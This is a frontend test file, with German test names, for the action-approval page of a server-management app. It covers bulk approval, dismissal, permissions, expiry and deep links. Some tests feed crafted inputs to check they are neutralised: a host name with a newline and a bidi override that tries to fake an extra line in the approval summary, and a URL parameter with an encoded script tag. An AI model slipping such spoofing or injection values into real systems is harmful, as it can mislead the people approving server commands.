        display: ["Büro", "Bu\u0308ro"],
        shown: ["Büro (pc)", "Bu\u0308ro (backup)"],
      },
    ])("unterscheidet Server bei $fall", async ({ names, display, shown }) => {
      const hosts = names.map((name, i) => ({ id: `h${i + 1}`, name, display_name: display[i] }));
      const rows = hosts.map(({ id }) => ({ ...ROWS[0]!, id: `a-${id}`, host_id: id, action_type: "vm.shutdown", payload: {} }));
      const { text, entries } = await openDetails(rows, hosts);

      const cells = document.querySelectorAll('td[data-label="Server"]');
      expect([...cells].map((cell) => cell.textContent)).toEqual(shown);
      expect(text).toContain(`; Server: ${shown.join(", ")})`);
      expect(entries).toEqual(shown.map((name) => `vm.shutdown auf ${name}:\nKeine weiteren Angaben`));
    });

    it("behauptet bei ausgeblendeten Angaben nicht, es gebe keine", async () => {
      const { entries } = await openDetails([{ ...ROWS[0]!, action_type: "vm.shutdown", payload: {}, payload_hidden: true }], HOSTS);
      expect(entries).toEqual(["vm.shutdown auf Proxmox-Knoten pve2:\nBefehl nur für Nutzer mit Server-Rechten sichtbar"]);
    });

    it("zeigt einen Servernamen mit Zeilenumbruch und Richtungszeichen überall in einer Zeile", async () => {
      const hosts = [{ id: "h1", name: "nas", display_name: "nas\n• snapname: test\u202E" }];
      const shown = '"nas\\n• snapname: test⟦U+202E⟧"';
      const { text } = await openDetails([{ ...ROWS[0]!, action_type: "vm.shutdown", payload: {} }], hosts);

      expect(text).toContain(`; Server: ${shown})`);
      expect(text.split("\n")).toContain(`vm.shutdown auf ${shown}:`);
      expect(text.split("\n").filter((line) => line.startsWith("• snapname"))).toEqual([]);
      expect(text).not.toContain("\u202E");
      expect(screen.getByText(shown, { selector: "td" })).toHaveAttribute("data-label", "Server");
      expect(screen.getByRole("checkbox", { name: /^Auswählen: /, hidden: true })).toHaveAccessibleName(expect.stringContaining(`auf ${shown}`));
    });

    it("bietet bei nur hohen Risiken keine Sammel-Freigabe an", async () => {
      loginAsAdmin();
      vi.stubGlobal("fetch", mockFetch(undefined, [{ ...PROPOSED_ACTION, risk: "critical", payload: { command: "reboot" } }]));
      render(<ActionsPage />);

      await screen.findByText("proxmox/vm.stop");
      fireEvent.click(screen.getByLabelText("Alle auswählen"));
      expect(screen.getByRole("button", { name: "Ausgewählte freigeben (0)" })).toBeDisabled();
    });

    it("zeigt ohne jede Berechtigung weder Kästchen noch Sammel-Knöpfe", async () => {
      useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u3", username: "gast", display_name: null, email: null, is_owner: false, locale: "de", permissions: ["hosts.read"] } });
      vi.stubGlobal("fetch", mockFetch());
      render(<ActionsPage />);

      await screen.findByText("proxmox/vm.stop");
      expect(screen.queryByRole("checkbox")).toBeNull();
      expect(screen.queryByRole("button", { name: /Ausgewählte/ })).toBeNull();
    });

    it("ist gegen Doppelklick gesichert: jede Aktion wird nur einmal freigegeben", async () => {
      loginAsAdmin();
      const calls: string[] = [];
      vi.stubGlobal("fetch", mockBulkFetch({
        b1: () => new Response(JSON.stringify({ ...ROWS[0], status: "succeeded" }), { status: 200 }),
        b2: () => new Response(JSON.stringify({ ...ROWS[1], status: "succeeded" }), { status: 200 }),
        b3: () => new Response(JSON.stringify({ ...ROWS[2], status: "succeeded" }), { status: 200 }),
        b4: () => new Response(JSON.stringify({ ...ROWS[3], status: "succeeded" }), { status: 200 }),
      }, calls));
      render(
        <>
          <ActionsPage />
          <GlobalDialogs />
        </>,
      );

      await screen.findByText("Wartung ki-server");
      fireEvent.click(screen.getByLabelText("Alle auswählen"));
      const button = screen.getByRole("button", { name: "Ausgewählte freigeben (4)" });
      fireEvent.click(button);
      fireEvent.click(button); // zweiter Klick, bevor der Dialog beantwortet ist
      fireEvent.click(await screen.findByRole("button", { name: "Freigeben" }));

      expect(await screen.findByText("4 gestartet")).toBeInTheDocument();
      expect(calls).toHaveLength(4);
      // Kein zweiter Dialog nach dem ersten Durchlauf.
      expect(screen.queryByRole("dialog")).toBeNull();
    });

    it("gibt nichts frei, wenn die Rückfrage abgebrochen wird", async () => {
      loginAsAdmin();
      const calls: string[] = [];
      vi.stubGlobal("fetch", mockBulkFetch({}, calls));
      render(
        <>
          <ActionsPage />
          <GlobalDialogs />
        </>,
      );

      await screen.findByText("Wartung ki-server");
      fireEvent.click(screen.getByLabelText("Alle auswählen"));
      fireEvent.click(screen.getByRole("button", { name: "Ausgewählte freigeben (4)" }));
      fireEvent.click(await screen.findByRole("button", { name: "Abbrechen" }));

      await waitFor(() => expect(screen.getByRole("button", { name: "Ausgewählte freigeben (4)" })).toBeEnabled());
      expect(calls).toEqual([]);
    });

    it("verwirft die ausgewählten Aktionen", async () => {
      loginAsAdmin();
      const calls: string[] = [];
      vi.stubGlobal("fetch", mockBulkFetch({}, calls));
      render(
        <>
          <ActionsPage />
          <GlobalDialogs />
        </>,
      );

      await screen.findByText("Wartung ki-server");
      const boxes = screen.getAllByLabelText(/Auswählen: proxmox\/vm\.stop auf Proxmox-Knoten pve2/);
      expect(boxes).toHaveLength(4);
      fireEvent.click(boxes[0]!);
      fireEvent.click(boxes[2]!);
      fireEvent.click(screen.getByRole("button", { name: "Ausgewählte verwerfen (2)" }));
      expect(await screen.findByRole("dialog")).toHaveTextContent("2 ausgewählte Aktionen verwerfen");
      fireEvent.click(screen.getByRole("button", { name: "Bestätigen" }));

      expect(await screen.findByText("2 verworfen")).toBeInTheDocument();
      expect(calls).toEqual(["/actions/b1/dismiss", "/actions/b3/dismiss"]);
    });
  });
});

/**
 * Namen statt Kennungen: das Backend liefert `ext_name` (Name der Erweiterung, auch zu einer alten Kennung einer
 * umbenannten) und `action_label` (Name der Aktionsart) mit. Fehlt einer, steht seine rohe Kennung da.
 */
describe("ActionsPage: Namen statt Kennungen", () => {
  const SHIELD_ACTION = {
    ...PROPOSED_ACTION, id: "a1", ext_id: "shield", action_type: "nexus_soc.upgrade",
    ext_name: "Nodvard Shield", action_label: "Updates einspielen", reason: "Updates", gate_decision: {}, result: {},
  };

  it("zeigt in der Tabelle Erweiterung und Aktion mit Namen, die Kennungen nur als Tooltip", async () => {
    loginAsAdmin();
    vi.stubGlobal("fetch", mockFetch(undefined, [SHIELD_ACTION]));
    render(<ActionsPage />);

    const title = await screen.findByText("Nodvard Shield · Updates einspielen");
    expect(title).toHaveAttribute("title", "shield/nexus_soc.upgrade");
    expect(screen.queryByText(/nexus_soc\.upgrade/)).toBeNull();
    expect(screen.getByRole("checkbox", { name: "Auswählen: Nodvard Shield · Updates einspielen auf Proxmox-Knoten pve2" })).toBeInTheDocument();
  });

  it("ersetzt einen fehlenden Namen durch die Kennung", async () => {
    loginAsAdmin();
    const onlyExtension = { ...SHIELD_ACTION, id: "a1", action_label: null };
    const onlyLabel = { ...SHIELD_ACTION, id: "a2", ext_name: null, reason: "Nur Aktion" };
    vi.stubGlobal("fetch", mockFetch(undefined, [onlyExtension, onlyLabel]));
    render(<ActionsPage />);

    expect(await screen.findByText("Nodvard Shield · nexus_soc.upgrade")).toBeInTheDocument();
    expect(screen.getByText("shield · Updates einspielen")).toBeInTheDocument();
  });

  it("ohne beide Namen (Erweiterung entfernt, älteres Backend) steht wie bisher ext_id/action_type da", async () => {
    loginAsAdmin();
    const { ext_name: _a, action_label: _b, ...plain } = SHIELD_ACTION;
    vi.stubGlobal("fetch", mockFetch(undefined, [plain]));
    render(<ActionsPage />);

    const cell = await screen.findByText("shield/nexus_soc.upgrade");
    expect(cell).not.toHaveAttribute("title");
  });

  it("Befehle von der Server-Seite (ext_id core) zeigen nur den Namen der Aktion, „core“ steht nur im Tooltip", async () => {
    loginAsAdmin();
    const fromHostPage = { ...SHIELD_ACTION, ext_id: "core", action_type: "shell.exec", action_label: "Shell-Befehl ausführen", ext_name: null };
    vi.stubGlobal("fetch", mockFetch(undefined, [fromHostPage]));
    render(<ActionsPage />);

    const title = await screen.findByText("Shell-Befehl ausführen");
    expect(title).toHaveAttribute("title", "core/shell.exec");
    expect(screen.queryByText(/core ·/)).toBeNull();
    expect(screen.getByRole("checkbox", { name: "Auswählen: Shell-Befehl ausführen auf Proxmox-Knoten pve2" })).toBeInTheDocument();
  });

  it("meldet das Ergebnis einer Freigabe mit dem Namen der Aktion", async () => {
    loginAsAdmin();
    vi.stubGlobal("fetch", mockFetch(undefined, [SHIELD_ACTION]));
    render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));

    expect(await screen.findByText("Updates einspielen: Ausgeführt")).toBeInTheDocument();
    expect(screen.queryByText(/nexus_soc\.upgrade/)).toBeNull();
  });

  it("fragt beim Ablehnen und Verwerfen mit dem Namen der Aktion", async () => {
    loginAsAdmin();
    vi.stubGlobal("fetch", mockFetch(undefined, [SHIELD_ACTION]));
    render(<><ActionsPage /><GlobalDialogs /></>);

    fireEvent.click(await screen.findByRole("button", { name: "Ablehnen" }));
    expect(await screen.findByRole("dialog")).toHaveTextContent('Ablehnen von "Updates einspielen", Begründung:');
    fireEvent.click(screen.getByRole("button", { name: "Abbrechen" }));
    await waitFor(() => expect(screen.queryByRole("dialog")).toBeNull());

    fireEvent.click(screen.getByRole("button", { name: "Verwerfen" }));
    expect(await screen.findByRole("dialog")).toHaveTextContent('"Updates einspielen" verwerfen, ohne sie auszuführen?');
  });

  it("meldet „läuft im Hintergrund“ und danach das Ergebnis mit dem Namen der Aktion", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    const counters = { polls: 0, lists: 0 };
    vi.stubGlobal("fetch", mockBackgroundFetch([
      { status: "executing" },
      { status: "failed", result: { success: false, error: "Paketquelle nicht erreichbar" } },
    ], counters, SHIELD_ACTION));
    render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));
    expect(await screen.findByText(/^Updates einspielen: Läuft im Hintergrund/)).toBeInTheDocument();
    await act(() => vi.advanceTimersByTimeAsync(3000));
    await act(() => vi.advanceTimersByTimeAsync(3000));
    expect(await screen.findByText("Updates einspielen: Fehlgeschlagen: Paketquelle nicht erreichbar")).toBeInTheDocument();
    expect(screen.queryByText(/nexus_soc\.upgrade/)).toBeNull();
  });

  it("nennt die Aktion auch bei „wurde schon bestätigt“ und beim Aufgeben nach einer Stunde mit ihrem Namen", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    const counters = { polls: 0, lists: 0 };
    const background = mockBackgroundFetch([{ status: "executing" }], counters, SHIELD_ACTION);
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = typeof input === "string" ? input : input.toString();
      if (url.endsWith("/approve") && init?.method === "POST") {
        return new Response(JSON.stringify({ detail: "Vorschlag ist nicht mehr im Zustand 'proposed' (jetzt: 'executing')." }), { status: 409 });
      }
      return background(input, init);
    }));
    render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));
    expect(await screen.findByText(/^Updates einspielen: Wurde schon bestätigt\. Läuft im Hintergrund/)).toBeInTheDocument();

    await act(() => vi.advanceTimersByTimeAsync(60 * 60 * 1000 + 3000));
    expect(await screen.findByText(/^Updates einspielen: Läuft seit über einer Stunde/)).toBeInTheDocument();
  });

  it("zeigt in der Rückfrage zur Sammel-Freigabe den Namen der Aktion vor ihrem Befehl", async () => {
    loginAsAdmin();
    const withCommand = { ...SHIELD_ACTION, risk: "medium", payload: { command: "apt-get upgrade -y" }, gate_decision: { command_field: "command" } };
    vi.stubGlobal("fetch", mockFetch(undefined, [withCommand]));
    render(<><ActionsPage /><GlobalDialogs /></>);

    await screen.findByText("Updates");
    fireEvent.click(screen.getByLabelText("Alle auswählen"));
    fireEvent.click(screen.getByRole("button", { name: "Ausgewählte freigeben (1)" }));

    const dialog = await screen.findByRole("dialog");
    expect(dialog).toHaveTextContent("Updates einspielen auf Proxmox-Knoten pve2: apt-get upgrade -y");
    expect(dialog).not.toHaveTextContent("nexus_soc.upgrade");
  });

  it("nennt bei einer Sammel-Freigabe, die an einer fehlenden Berechtigung scheitert, die Aktion mit Namen", async () => {
    loginAsAdmin();
    const row = { ...SHIELD_ACTION, risk: "medium" };
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = typeof input === "string" ? input : input.toString();
      const method = init?.method ?? "GET";
      if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      if (url.endsWith("/api/v1/actions/a1/approve?wait=0") && method === "POST") {
        return new Response(JSON.stringify({ detail: "Berechtigung 'actions.approve:medium' fehlt." }), { status: 403 });
      }
      if (url.includes("/api/v1/actions") && method === "GET") return new Response(JSON.stringify([row]), { status: 200 });
      throw new Error(`Unerwarteter Fetch: ${method} ${url}`);
    }));
    render(<><ActionsPage /><GlobalDialogs /></>);

    await screen.findByText("Updates");
    fireEvent.click(screen.getByLabelText("Alle auswählen"));
    fireEvent.click(screen.getByRole("button", { name: "Ausgewählte freigeben (1)" }));
    fireEvent.click(await screen.findByRole("button", { name: "Freigeben" }));

    expect(await screen.findByText(/1 gesperrt: Nodvard Shield · Updates einspielen: Berechtigung 'actions\.approve:medium' fehlt\./)).toBeInTheDocument();
  });

  it("nennt in der Rückfrage zur Sammel-Freigabe die Aktion mit Namen", async () => {
    loginAsAdmin();
    const second = { ...SHIELD_ACTION, id: "a2", reason: "Noch mehr Updates", risk: "medium" };
    vi.stubGlobal("fetch", mockFetch(undefined, [{ ...SHIELD_ACTION, risk: "medium" }, second]));
    render(<><ActionsPage /><GlobalDialogs /></>);

    await screen.findByText("Updates");
    fireEvent.click(screen.getByLabelText("Alle auswählen"));
    fireEvent.click(screen.getByRole("button", { name: "Ausgewählte freigeben (2)" }));

    const dialog = await screen.findByRole("dialog");
    expect(dialog).toHaveTextContent("Nodvard Shield · Updates einspielen ×2");
    expect(dialog).not.toHaveTextContent("shield");
  });
});

describe("Restzeit und Risiko auf Deutsch", () => {
  it("expiryText: Minuten, Stunden, Tage, gleich und ohne Frist", () => {
    const now = Date.parse("2026-10-08T10:00:00Z");
    expect(expiryText("2026-10-08T10:30:00Z", now)).toEqual({ text: "läuft ab in 30 Min.", soon: true });
    expect(expiryText("2026-10-08T15:59:00Z", now)).toEqual({ text: "läuft ab in 5 Std.", soon: false });
    expect(expiryText("2026-10-11T10:00:00Z", now)).toEqual({ text: "läuft ab in 3 Tagen", soon: false });
    expect(expiryText("2026-10-08T10:00:30Z", now)).toEqual({ text: "läuft gleich ab", soon: true });
    expect(expiryText("2026-10-08T10:00:00Z", now)).toEqual({ text: "abgelaufen, kann nicht mehr bestätigt werden", soon: true });
    expect(expiryText("2026-10-08T09:00:00Z", now)).toEqual({ text: "abgelaufen, kann nicht mehr bestätigt werden", soon: true });
    expect(expiryText(null, now)).toBeNull();
    expect(expiryText("kaputt", now)).toBeNull();
  });

  it("zeigt bei einem offenen Vorschlag die Restzeit und das Risiko auf Deutsch", async () => {
    const expires = new Date(Date.now() + 5 * 3600 * 1000 + 60000).toISOString();
    vi.stubGlobal("fetch", mockFetch(undefined, [{ ...PROPOSED_ACTION, expires_at: expires }]));
    render(<ActionsPage />);
    expect(await screen.findByTestId("expires-a1")).toHaveTextContent("läuft ab in 5 Std.");
    expect(screen.getByText("hoch")).toHaveAttribute("title", "high");
    expect(RISK_LABEL.critical).toBe("kritisch");
  });

  it("isOverdue gilt nur für offene Vorschläge mit verstrichener Frist", () => {
    const now = Date.parse("2026-10-08T10:00:00Z");
    expect(isOverdue({ status: "proposed", expires_at: "2026-10-08T09:59:00Z" }, now)).toBe(true);
    expect(isOverdue({ status: "proposed", expires_at: "2026-10-08T10:01:00Z" }, now)).toBe(false);
    expect(isOverdue({ status: "expired", expires_at: "2026-10-08T09:59:00Z" }, now)).toBe(false);
    expect(isOverdue({ status: "proposed", expires_at: null }, now)).toBe(false);
    expect(isOverdue({ status: "proposed", expires_at: "kaputt" }, now)).toBe(false);
  });

  it("ein abgelaufener, noch offener Vorschlag heißt „Abgelaufen“ und lässt sich nur noch verwerfen", async () => {
    loginAsAdmin();
    const past = new Date(Date.now() - 60000).toISOString();
    vi.stubGlobal("fetch", mockFetch(undefined, [
      { ...PROPOSED_ACTION, risk: "low", expires_at: past },
      { ...PROPOSED_ACTION, id: "a2", risk: "low" },
    ]));
    render(<ActionsPage />);
    const overdue = (await screen.findByTestId("expires-a1")).closest("tr")!;
    expect(within(overdue).getByText("Abgelaufen")).toBeInTheDocument();
    expect(within(overdue).queryByText("Wartet")).not.toBeInTheDocument();
    expect(within(overdue).queryByRole("button", { name: "Bestätigen" })).not.toBeInTheDocument();
    expect(within(overdue).queryByRole("button", { name: "Ablehnen" })).not.toBeInTheDocument();
    expect(within(overdue).getByRole("button", { name: "Verwerfen" })).toBeEnabled();
    const open = screen.getAllByRole("row").find((row) => row !== overdue && within(row).queryByText("Wartet"))!;
    expect(within(open).getByRole("button", { name: "Bestätigen" })).toBeInTheDocument();

    fireEvent.click(screen.getByLabelText("Alle auswählen"));
    expect(screen.getByRole("button", { name: "Ausgewählte freigeben (1)" })).toBeEnabled();
    expect(screen.getByRole("button", { name: "Ausgewählte verwerfen (2)" })).toBeEnabled();
  });

  it("die Restzeit läuft mit, ohne dass die Liste neu geladen wird", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    try {
      const expires = new Date(Date.now() + 61 * 60000 + 30000).toISOString();
      const fetchMock = mockFetch(undefined, [{ ...PROPOSED_ACTION, expires_at: expires }]);
      vi.stubGlobal("fetch", fetchMock);
      render(<ActionsPage />);
      expect(await screen.findByTestId("expires-a1")).toHaveTextContent("läuft ab in 1 Std.");
      const loads = fetchMock.mock.calls.length;
      await act(async () => { vi.advanceTimersByTime(2 * 60000); });
      expect(screen.getByTestId("expires-a1")).toHaveTextContent("läuft ab in 59 Min.");
      expect(fetchMock.mock.calls.length).toBe(loads);
    } finally {
      vi.useRealTimers();
    }
  });
});

describe("Aus der Meldung direkt zur Freigabe (?action=)", () => {
  afterEach(() => {
    window.history.replaceState(null, "", "/");
  });

  it("liest nur eine schlichte Kennung", () => {
    expect(focusedActionId("?action=a1")).toBe("a1");
    expect(focusedActionId("?action=01a1-2fd8")).toBe("01a1-2fd8");
    expect(focusedActionId("")).toBeNull();
    expect(focusedActionId("?action=")).toBeNull();
    expect(focusedActionId("?action=a1%3Cscript%3E")).toBeNull();
    expect(focusedActionId(`?action=${"a".repeat(65)}`)).toBeNull();
  });

  /** Liste wie `mockFetch`, `GET /actions/<id>` liefert die einzelne Aktion (wie der echte Kern). */
  function focusFetch(calls: string[], one: Record<string, unknown> = PROPOSED_ACTION, list: Record<string, unknown>[] = [PROPOSED_ACTION]) {
    return vi.fn(async (input: RequestInfo | URL) => {
      const url = typeof input === "string" ? input : input.toString();
      calls.push(url);
      if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      if (url.endsWith(`/api/v1/actions/${String(one.id)}`)) return new Response(JSON.stringify(one), { status: 200 });
      if (url.includes("/api/v1/actions")) return new Response(JSON.stringify(list), { status: 200 });
      throw new Error(`Unerwarteter Fetch: ${url}`);
    });
  }

  it("hebt die Aktion aus dem Link in der Liste hervor, ohne sie doppelt zu zeigen", async () => {
    window.history.replaceState(null, "", "/actions?action=a1");
    loginAsAdmin();
    const calls: string[] = [];
    vi.stubGlobal("fetch", focusFetch(calls));
    render(<ActionsPage />);
    const row = await screen.findByTestId("focused-action");
    expect(row).toHaveTextContent("Testabschaltung");
    expect(calls.some((c) => c.endsWith("/api/v1/actions/a1"))).toBe(true);
    await waitFor(() => expect(calls.filter((c) => c.endsWith("/api/v1/actions/a1"))).toHaveLength(1));
    expect(screen.getAllByRole("row")).toHaveLength(2);
    expect(screen.getAllByTestId("focused-action")).toHaveLength(1);
  });

  it("folgt einem neuen Link, wenn die Seite schon offen ist", async () => {
    loginAsAdmin();
    const calls: string[] = [];
    const other = { ...PROPOSED_ACTION, id: "a2", reason: "Zweite Aktion" };
    vi.stubGlobal("fetch", focusFetch(calls, other, [PROPOSED_ACTION, other]));
    const router = createMemoryRouter([{ path: "/actions", element: <ActionsPage /> }], { initialEntries: ["/actions"] });
    render(<RouterProvider router={router} />);
    expect(await screen.findByText("Testabschaltung")).toBeInTheDocument();
    expect(screen.queryByTestId("focused-action")).toBeNull();
    await act(async () => {
      await router.navigate("/actions?action=a2");
    });
    expect(await screen.findByTestId("focused-action")).toHaveTextContent("Zweite Aktion");
  });

  it("behält die zuletzt verlinkte Aktion bei verspäteter Detailantwort", async () => {
    loginAsAdmin();
    let respond!: (response: Response) => void;
    const stale = new Promise<Response>((resolve) => { respond = resolve; });
    const other = { ...PROPOSED_ACTION, id: "a2", reason: "Zweite Aktion" };
    const fetchActions = focusFetch([], other, []);
    const fetchDetail = vi.fn(async (input: RequestInfo | URL) => {
      return String(input).endsWith("/api/v1/actions/a1") ? stale : fetchActions(input);
    });
    vi.stubGlobal("fetch", fetchDetail);
    const router = createMemoryRouter([{ path: "/actions", element: <ActionsPage /> }],
      { initialEntries: ["/actions?action=a1"] });
    render(<RouterProvider router={router} />);

    expect(fetchDetail.mock.calls.some(([input]) => String(input).endsWith("/api/v1/actions/a1"))).toBe(true);
    await act(async () => { await router.navigate("/actions?action=a2"); });
    expect(await screen.findByTestId("focused-action")).toHaveTextContent("Zweite Aktion");

    await act(async () => respond(Response.json(PROPOSED_ACTION)));
    expect(screen.getByTestId("focused-action")).toHaveTextContent("Zweite Aktion");
    expect(screen.queryByText("Testabschaltung")).toBeNull();
  });

  it("ein Netzfehler sagt etwas anderes als eine fehlende Aktion", async () => {
    window.history.replaceState(null, "", "/actions?action=a7");
    loginAsAdmin();
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) => {
      const url = typeof input === "string" ? input : input.toString();
      if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      if (url.endsWith("/api/v1/actions/a7")) return new Response(JSON.stringify({ detail: "Kaputt." }), { status: 500 });
      if (url.includes("/api/v1/actions")) return new Response(JSON.stringify([PROPOSED_ACTION]), { status: 200 });
      throw new Error(`Unerwarteter Fetch: ${url}`);
    }));
    render(<ActionsPage />);
    expect(await screen.findByText(/Die Aktion aus dem Link ließ sich gerade nicht laden/)).toBeInTheDocument();
    expect(screen.queryByText("Die Aktion aus dem Link gibt es nicht (mehr) oder du darfst sie nicht sehen.")).toBeNull();
  });

  it("eine angeheftete Aktion, die gerade läuft, wird nachgeladen und hat keinen Auswahl-Haken", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    window.history.replaceState(null, "", "/actions?action=a5");
    loginAsAdmin();
    const calls: string[] = [];
    const running = { ...PROPOSED_ACTION, id: "a5", status: "executing", reason: "Läuft gerade" };
    vi.stubGlobal("fetch", focusFetch(calls, running, []));
    render(<ActionsPage />);
    expect(await screen.findByTestId("focused-action")).toHaveTextContent("Läuft gerade");
    expect(screen.queryByRole("checkbox")).toBeNull();
    const before = calls.filter((c) => c.endsWith("/api/v1/actions/a5")).length;
    await act(async () => {
      await vi.advanceTimersByTimeAsync(3500);
    });
    expect(calls.filter((c) => c.endsWith("/api/v1/actions/a5")).length).toBeGreaterThan(before);
  });

  it("eine angeheftete wartende Aktion aus einem anderen Filter zählt die Sammel-Freigabe nicht mit", async () => {
    window.history.replaceState(null, "", "/actions?action=a3");
    loginAsAdmin();
    const pinned = { ...PROPOSED_ACTION, id: "a3", reason: "Angeheftet" };
    vi.stubGlobal("fetch", focusFetch([], pinned, []));
    render(<ActionsPage />);
    expect(await screen.findByTestId("focused-action")).toHaveTextContent("Angeheftet");
    expect(screen.queryByRole("checkbox")).toBeNull();
  });

  it("zeigt die Aktion oben, auch wenn sie nicht mehr offen ist", async () => {
    window.history.replaceState(null, "", "/actions?action=a9");
    loginAsAdmin();
    const done = { ...PROPOSED_ACTION, id: "a9", status: "succeeded" };
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) => {
      const url = typeof input === "string" ? input : input.toString();
      if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      if (url.endsWith("/api/v1/actions/a9")) return new Response(JSON.stringify(done), { status: 200 });
      if (url.includes("/api/v1/actions")) return new Response(JSON.stringify([PROPOSED_ACTION]), { status: 200 });
      throw new Error(`Unerwarteter Fetch: ${url}`);
    }));
    render(<ActionsPage />);
    const row = await screen.findByTestId("focused-action");
    const rows = screen.getAllByRole("row");
    expect(rows[1]).toBe(row);
    expect(rows).toHaveLength(3);
  });

  it("sagt Bescheid, wenn es die Aktion aus dem Link nicht gibt", async () => {
    window.history.replaceState(null, "", "/actions?action=weg");
    loginAsAdmin();
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) => {
      const url = typeof input === "string" ? input : input.toString();
      if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      if (url.endsWith("/api/v1/actions/weg")) return new Response(JSON.stringify({ detail: "Unbekannte Aktion." }), { status: 404 });
      if (url.includes("/api/v1/actions")) return new Response(JSON.stringify([PROPOSED_ACTION]), { status: 200 });
      throw new Error(`Unerwarteter Fetch: ${url}`);
    }));
    render(<ActionsPage />);
    expect(await screen.findByText("Die Aktion aus dem Link gibt es nicht (mehr) oder du darfst sie nicht sehen.")).toBeInTheDocument();
    expect(screen.queryByTestId("focused-action")).toBeNull();
  });
});

describe("ActionsPage: Ladefehler", () => {
  it("nennt den Grund und lädt mit „Erneut versuchen“ nach", async () => {
    loginAsAdmin();
    let fail = true;
    const ok = mockFetch();
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (fail && url.includes("/api/v1/actions") && (init?.method ?? "GET") === "GET") {
        return new Response(JSON.stringify({ detail: "Datenbank gesperrt" }), { status: 500 });
      }
      return ok(input, init);
    }));
    render(<ActionsPage />);
    const error = await screen.findByTestId("load-error");
    expect(error.textContent).toContain("Die Liste der Aktionen ließ sich gerade nicht laden: Datenbank gesperrt");
    fail = false;
    fireEvent.click(screen.getByRole("button", { name: "Erneut versuchen" }));
    expect(await screen.findByText("Proxmox-Knoten pve2")).toBeInTheDocument();
    expect(screen.queryByTestId("load-error")).toBeNull();
  });

  it("leerer Zustand erklärt Entstehung mit erstem Schritt und verwendet keine doppelten Bindestriche", async () => {
    loginAsAdmin();
    vi.stubGlobal("fetch", mockFetch(undefined, []));
    render(<MemoryRouter><ActionsPage /></MemoryRouter>);
    const empty = await screen.findByTestId("actions-empty");
    expect(empty).toHaveTextContent("Keine Aktionen in diesem Filter.");
    expect(empty).toHaveTextContent("Einträge entstehen");
    expect(within(empty).getByRole("link")).toHaveAttribute("href", "/settings/automation");
    expect(document.body.textContent).not.toContain("--");
  });

  it("Dock nennt auf der Aktionen-Seite keine fremden Module und verlinkt im Leerzustand auf Docker", async () => {
    const previous = useEditionStore.getState();
    useEditionStore.setState({
      edition: { ...DECK_EDITION, id: "dock", product_name: "Nodvard Dock", choose_modules: false, repo_tools: false },
      loaded: true,
    });
    try {
      loginAsAdmin();
      vi.stubGlobal("fetch", mockFetch(undefined, []));
      render(<MemoryRouter><ActionsPage /></MemoryRouter>);
      const empty = await screen.findByTestId("actions-empty");
      expect(within(empty).getByRole("link", { name: "Docker öffnen" })).toHaveAttribute("href", "/ext/docker/matrix");
      expect(document.body.textContent).not.toMatch(/Skripte|Nodvard KI|Nodvard Shield|Container-Wache|--/);
    } finally {
      useEditionStore.setState(previous);
    }
  });
});
